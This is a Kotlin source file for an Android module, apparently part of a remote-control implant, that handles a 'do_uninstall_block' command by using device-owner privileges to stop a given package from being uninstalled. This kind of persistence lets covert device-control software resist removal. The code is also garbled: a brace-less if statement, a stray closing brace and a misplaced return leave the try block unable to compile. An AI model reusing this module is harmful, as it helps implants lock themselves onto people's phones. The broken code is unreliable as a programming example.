package com.platform.agent.modules

import android.content.Context
import com.platform.agent.oem.DeviceOwnerHelper
import org.json.JSONObject

object DoUninstallBlockModule : ImplantModule {
    override val commandName = "do_uninstall_block"
    override val sensitive = true

    override fun execute(context: Context, params: JSONObject): JSONObject {
        return try {
            val pkg = params.optString("package", "").trim()
            if (pkg.isEmpty())
            val result = JSONObject().put("ok", false).put("error", "missing_package")
        val blocked = params.optBoolean("blocked", true)
        return DeviceOwnerHelper.setUninstallBlocked(context, pkg, blocked)
    }
            if (result is JSONObject && !result.has("ok")) result.put("ok", true)
            result
        } catch (e: Exception) {
            JSONObject().put("ok", false).put("error", e.message ?: "do_uninstall_block_failed")
        }
    }
